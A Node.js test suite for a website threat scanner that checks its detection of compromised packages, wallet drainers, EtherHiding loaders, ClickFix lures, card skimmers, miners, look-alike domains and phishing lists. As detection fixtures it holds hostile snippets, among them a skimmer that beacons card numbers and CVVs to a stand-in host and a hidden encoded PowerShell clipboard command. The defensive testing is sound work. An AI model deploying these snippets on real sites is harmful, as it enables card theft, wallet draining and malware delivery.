'use strict';
// Malware, phishing-list, wallet-safety, look-alike and upload checks. Everything runs against local
// servers and fixed list contents: no request leaves this machine.
const test = require('node:test');
const assert = require('node:assert/strict');
const { execFileSync } = require('node:child_process');
const { domainToASCII } = require('node:url');

const { malware, knownBad } = require('../src/rules/malware');
const T = require('../src/web/threats');
const { fromLists, isShared, PLATFORM_ROOTS } = require('../src/web/intel');
const { scanSite } = require('../src/web/site');
const { fingerprint, diff, notify } = require('../src/web/monitor');
const F = require('./helpers/site-fixture');

const LOCAL = { allowPrivate: true, anyPort: true };
let hasOpenssl = true;
try {
  execFileSync('openssl', ['version'], { stdio: 'ignore' });
} catch {
  hasOpenssl = false;
}
// Runs the malware rule on one blob and returns the finding ids.
const scan = (path, text, opts = {}) => {
  const out = [];
  malware({ path, text, binary: false }, (f) => out.push(f), opts);
  return out;
};
const ids = (path, text, opts) => scan(path, text, opts).map((f) => f.id);

test('known-bad package versions are recognised, clean ones are not', () => {
  assert.ok(knownBad('@ledgerhq/connect-kit', '1.1.6'));
  assert.ok(knownBad('@solana/web3.js', '1.95.7'));
  assert.ok(knownBad('chalk', '5.6.1'));
  assert.equal(knownBad('@ledgerhq/connect-kit', '1.1.8'), null);
  assert.equal(knownBad('chalk', '5.6.0'), null);
  assert.equal(knownBad('react', '18.2.0'), null);
});

test('malicious package versions are found in lockfiles and manifests', () => {
  assert.deepEqual(ids('package-lock.json', JSON.stringify({ packages: { 'node_modules/chalk': { version: '5.6.1' }, 'node_modules/react': { version: '18.2.0' } } })), ['malicious-package-version']);
  assert.deepEqual(ids('yarn.lock', '"@solana/web3.js@^1.95.0":\n  version "1.95.7"\n  resolved "x"\n'), ['malicious-package-version']);
  assert.deepEqual(ids('package-lock.json', JSON.stringify({ packages: { 'node_modules/react': { version: '18.2.0' } } })), []);
  // A clean installed version of a package that was once compromised must not trip.
  assert.deepEqual(ids('package-lock.json', JSON.stringify({ packages: { 'node_modules/@ledgerhq/connect-kit': { version: '1.1.8' } } })), []);
});

test('the September 2025 address-swapper is found by its own function names', () => {
  assert.ok(ids('bundle.js', 'function check' + 'ethereumw(){};const x=1;').includes('malware-address-swapper'));
  assert.ok(ids('bundle.js', 'const a="hi";').length === 0);
});

test('a wallet drainer is caught by behaviour, a normal dapp is not', () => {
  const drainer = `async function go(p){await p.request({method:"eth_sendTransaction",params:[{data:"0x095ea7b3"}]});` +
    `fetch("https://api.telegram.org/bot00");fetch("https://pro-openapi.debank.com/v1/user");` +
    `document.onkeydown=e=>{if(e.keyCode===123)e.preventDefault();};}setApprovalForAll;`;
  assert.ok(ids('app.js', drainer, { site: true }).includes('malware-drainer'));
  // A real dapp that asks for one approval and nothing else is not reported.
  assert.deepEqual(ids('app.js', 'await token.approve(spender, amount); await pool.deposit(amount);', { site: true }), []);
});

test('a named drainer kit is caught even without the other signals', () => {
  assert.ok(ids('x.js', 'const inferno' + 'Drainer = true; signTypedData_v4(addr);', { site: true }).includes('malware-drainer'));
});

test('EtherHiding (code pulled from a blockchain contract) is caught', () => {
  const t = `const w=new Web3("https://bsc-dataseed1.binance.org/");const r=await c.methods.get().call();eval(pako.inflate(atob(r)));`;
  assert.ok(ids('page.html', t, { site: true }).includes('malware-etherhiding'));
});

test('ClickFix (clipboard + system command + lure) is caught, a normal copy button is not', () => {
  const clickfix = `btn.onclick=()=>{navigator.clipboard.writeText('powershell -w hidden -enc aQBlAHgAIAAoAG4AZQB3AC0AbwBiAGoAZQBjAHQA');};` +
    `document.querySelector('.cap').innerText="Verify you are human: press Win+R";`;
  assert.ok(ids('v.html', clickfix, { site: true }).includes('malware-clickfix'));
  assert.deepEqual(ids('v.html', `copyBtn.onclick=()=>navigator.clipboard.writeText(location.href);`, { site: true }), []);
});

test('card skimmer and in-browser miner are caught', () => {
  const skim = `var _0x1a2b3c=1;var n=document.querySelector('[name=card_number]').value;var cvv=f.querySelector('[name=cvv]').value;new Image().src='https://x.example/c?d='+btoa(n+cvv);`;
  assert.ok(ids('checkout.js', skim, { site: true }).includes('malware-skimmer'));
  assert.ok(ids('m.js', 'var m=new CoinHive.Anonymous("KEY");m.start();', { site: true }).includes('malware-miner'));
});

test('look-alike domains are flagged, real ones and unrelated ones are not', () => {
  assert.equal(T.lookalike('metamask.io'), null);
  assert.equal(T.lookalike('app.uniswap.org'), null);
  assert.equal(T.lookalike('volpatodavide.com'), null);
  assert.equal(T.lookalike('purchase.com'), null); // contains "pancake"? no — must not false-match
  assert.equal(T.lookalike('metamask-support.com').brand, 'metamask.io');
  assert.equal(T.lookalike('uniswaq.org').brand, 'uniswap.org');
  assert.equal(T.lookalike(domainToASCII('metаmask.io')).how, 'look-alike characters'); // Cyrillic a
  assert.equal(T.lookalike('uniswap-airdrop.com').brand, 'uniswap.org');
});

test('registrable domain and RDAP parsing', () => {
  assert.equal(T.registrable('www.foo.co.uk'), 'foo.co.uk');
  assert.equal(T.registrable('a.b.example.com'), 'example.com');
  const rd = T.rdapInfo({ status: ['client transfer prohibited'], events: [{ eventAction: 'registration', eventDate: '2013-04-05T00:00:00Z' }, { eventAction: 'expiration', eventDate: '2027-04-05T00:00:00Z' }], entities: [{ roles: ['registrar'], vcardArray: ['vcard', [['fn', {}, 'text', 'Example Registrar']]] }] });
  assert.equal(rd.locked, true);
  assert.equal(rd.registrar, 'Example Registrar');
  assert.ok(rd.registered.startsWith('2013'));
});

test('phishing list lookup: subdomains match, allowlist and platform roots do not', () => {
  const intel = fromLists([
    { name: 'A', deny: ['evil.example', 'bad.example', 'victim.pages.dev'], allow: ['good.example'] },
    { name: 'B', deny: ['evil.example'] },
  ]);
  assert.equal(intel.lookup('safe.example'), null);
  assert.deepEqual(intel.lookup('evil.example').lists, ['A', 'B']); // listed by both
  assert.ok(intel.lookup('login.evil.example')); // subdomain of a listed domain
  assert.equal(intel.lookup('good.example'), null); // allowlisted
  // A single listed customer on a platform never taints the platform root or its neighbours.
  assert.ok(PLATFORM_ROOTS.has('pages.dev'));
  assert.equal(intel.lookup('pages.dev'), null);
  assert.equal(intel.lookup('other.pages.dev'), null);
  assert.ok(isShared('docs.google.com'));
});

test('wallet stack and unpinned CDN loading are detected', () => {
  const texts = [{ url: 'https://site/app.js', text: 'import { createAppKit } from "@reown/appkit"; const wc="@walletconnect/sign-client";' }];
  const scripts = [
    { url: 'https://cdn.jsdelivr.net/npm/@ledgerhq/connect-kit@1/dist/index.js', integrity: null }, // no exact version
    { url: 'https://cdn.jsdelivr.net/npm/ethers@6.9.0/dist/ethers.min.js', integrity: 'sha384-x' },
  ];
  const { stack } = T.walletStack(texts, scripts);
  const byId = Object.fromEntries(stack.map((s) => [s.id, s]));
  assert.ok(byId.reown && byId.walletconnect);
  assert.ok(byId.ledger.how.includes('cdn-floating')); // @1 lets the CDN serve any 1.x
  assert.ok(byId.ethers.how.includes('cdn-pinned-sri')); // @6.9.0 with integrity is the safe way
});

test(hasOpenssl ? 'full scan of an infected site flags the serious problems' : 'skipped (no openssl)', { skip: !hasOpenssl }, async () => {
  const site = await F.start({ infected: true });
  try {
    const r = await scanSite(`localhost:${site.port}`, {
      policy: LOCAL, ca: site.cert, httpPort: site.httpPort, resolver: F.mockResolver(), fetchJson: F.mockFetchJson(),
      intel: fromLists([{ name: 'Test list', deny: ['evil-phish.example', 'bad-cdn-domain.example'] }]), skipRegistrar: true, skipSubdomains: true, skipLibraries: true,
    });
    const have = new Set(r.findings.map((f) => f.id));
    for (const id of ['listed-resource', 'malware-drainer', 'telegram-exfil', 'seed-phrase-form', 'hidden-iframe', 'obfuscated-loader', 'conditional-redirect', 'wallet-cdn-unpinned']) {
      assert.ok(have.has(id), `expected ${id}; got ${[...have].join(', ')}`);
    }
    assert.equal(r.grade, 'F');
    assert.ok(r.wallet.connects);
    assert.ok(r.wallet.stack.some((w) => w.id === 'walletconnect'));
    assert.ok(r.findings.find((f) => f.id === 'upload-forms')); // listed, not tested (no deep)
  } finally {
    site.close();
  }
});

test(hasOpenssl ? 'the owner upload test finds a server that runs uploaded code' : 'skipped (no openssl)', { skip: !hasOpenssl }, async () => {
  const site = await F.start({ infected: true, executesPhp: true });
  try {
    const r = await scanSite(`localhost:${site.port}`, {
      policy: LOCAL, ca: site.cert, httpPort: site.httpPort, resolver: F.mockResolver(), fetchJson: F.mockFetchJson(),
      intel: fromLists([{ name: 'Test', deny: [] }]), skipRegistrar: true, skipSubdomains: true, skipLibraries: true,
      deep: true, uploadTest: true, supabaseUrlFor: () => 'https://127.0.0.1:1/x', firebaseUrlFor: () => 'https://127.0.0.1:1',
    });
    const have = new Set(r.findings.map((f) => f.id));
    assert.ok(have.has('upload-executes'), `expected upload-executes; got ${[...have].join(', ')}`);
    // The harmless test files really were uploaded, and nothing else.
    assert.ok(Object.keys(site.uploads).every((p) => /vaglio-[0-9a-f]+\./.test(p)));
  } finally {
    site.close();
  }
});

test('monitoring: a first scan is a baseline, risky changes raise an alert', () => {
  const base = { host: 'dapp.example', grade: 'A', score: 95, thirdParties: [{ domain: 'js.stripe.com' }], wallet: { connects: true, stack: [{ id: 'walletconnect', version: '2.11.0' }] }, findings: [] };
  const fp0 = fingerprint(base);
  const first = diff(null, fp0);
  assert.equal(first.alert, false);
  assert.equal(first.baseline, true);

  // A new script source and a changed wallet version: both alert.
  const changed = { ...base, grade: 'B', thirdParties: [{ domain: 'js.stripe.com' }, { domain: 'evil-cdn.example' }], wallet: { connects: true, stack: [{ id: 'walletconnect', version: '2.99.0' }] }, findings: [{ id: 'malware-drainer', severity: 'critical' }] };
  const d = diff(fp0, fingerprint(changed));
  assert.equal(d.alert, true);
  const texts = d.changes.map((c) => c.text).join(' | ');
  assert.match(texts, /New third-party script source: evil-cdn\.example/);
  assert.match(texts, /walletconnect changed version: 2\.11\.0 → 2\.99\.0/);
  assert.match(texts, /New serious finding: malware-drainer/);
  assert.match(texts, /Grade dropped from A to B/);

  // No change: no alert, nothing to send.
  const same = diff(fp0, fingerprint(base));
  assert.equal(same.alert, false);
  assert.equal(same.changes.length, 0);
});

test('monitoring: an alert is delivered to a webhook and Telegram', async () => {
  const calls = [];
  const fakeFetch = async (url, opts) => { calls.push({ url, body: JSON.parse(opts.body) }); return '{}'; };
  const report = { host: 'dapp.example', grade: 'B', score: 80, id: 'abc' };
  const result = { changes: [{ level: 'high', text: 'New third-party script source: evil.example.' }], alert: true };
  const out = await notify('dapp.example', report, result, { webhook: 'https://hook.example/x', telegram: { token: 't', chat: '42' } }, fakeFetch);
  assert.deepEqual(out.sent.sort(), ['telegram', 'webhook']);
  const hook = calls.find((c) => c.url.includes('hook.example'));
  assert.equal(hook.body.alert, true);
  assert.equal(hook.body.host, 'dapp.example');
  const tg = calls.find((c) => c.url.includes('telegram'));
  assert.equal(tg.body.chat_id, '42');
  assert.match(tg.body.text, /evil\.example/);
});

test('hidden navigation is not spam, injected link farms are', () => {
  const T = require('../src/web/threats');
  const same = (h) => h === 'site.test';
  const page = (links) => ({ html: `<html><body><div style="display:none">${links.map((l) => `<a href="${l}">x</a>`).join('')}</div></body></html>`, info: { frames: [], scripts: [], forms: [], refresh: [] } });
  // The owner's own project links in a collapsed menu: not spam, even across several domains.
  const pageAnchored = (items) => ({ html: `<html><body><div style="display:none">${items.map(([u, t]) => `<a href="${u}">${t}</a>`).join('')}</div></body></html>`, info: { frames: [], scripts: [], forms: [], refresh: [] } });
  assert.deepEqual(T.pageSigns(pageAnchored([['https://github.com/me/a', 'My repo'], ['https://mondolino.app', 'Mondolino'], ['https://mineworldsapp.com', 'Mined Worlds'], ['https://eternalgardenlife.com', 'Eternal Garden'], ['https://kardashevtimeline.com', 'Kardashev Timeline']]), same).map((s) => s.id), []);
  // Injected links with keyword-stuffed anchor text: spam.
  const spam = T.pageSigns(pageAnchored([['https://buy-x.ru/1', 'buy cheap viagra online'], ['https://c.top/2', 'best online casino bonus'], ['https://z.biz/3', 'payday loans fast']]), same);
  assert.equal(spam[0].id, 'spam-links');
  assert.equal(spam[0].severity, 'high');
});

test('a Telegram bot is suspicious in served code, normal in local code unless the token is written in it', () => {
  const call = 'await fetch(`https://api.telegram.org/bot${cfg.token}/sendMessage`, { method: "POST" });';
  assert.deepEqual(ids('alerts.js', call), []);
  assert.ok(ids('alerts.js', call, { site: true }).includes('telegram-exfil'));
  const hardcoded = 'fetch("https://api.telegram.org/bot123456789:AAFakeTokenFakeTokenFakeTokenFake00/sendMessage")';
  const f = scan('alerts.js', hardcoded).find((x) => x.id === 'telegram-exfil');
  assert.equal(f.severity, 'high');
});
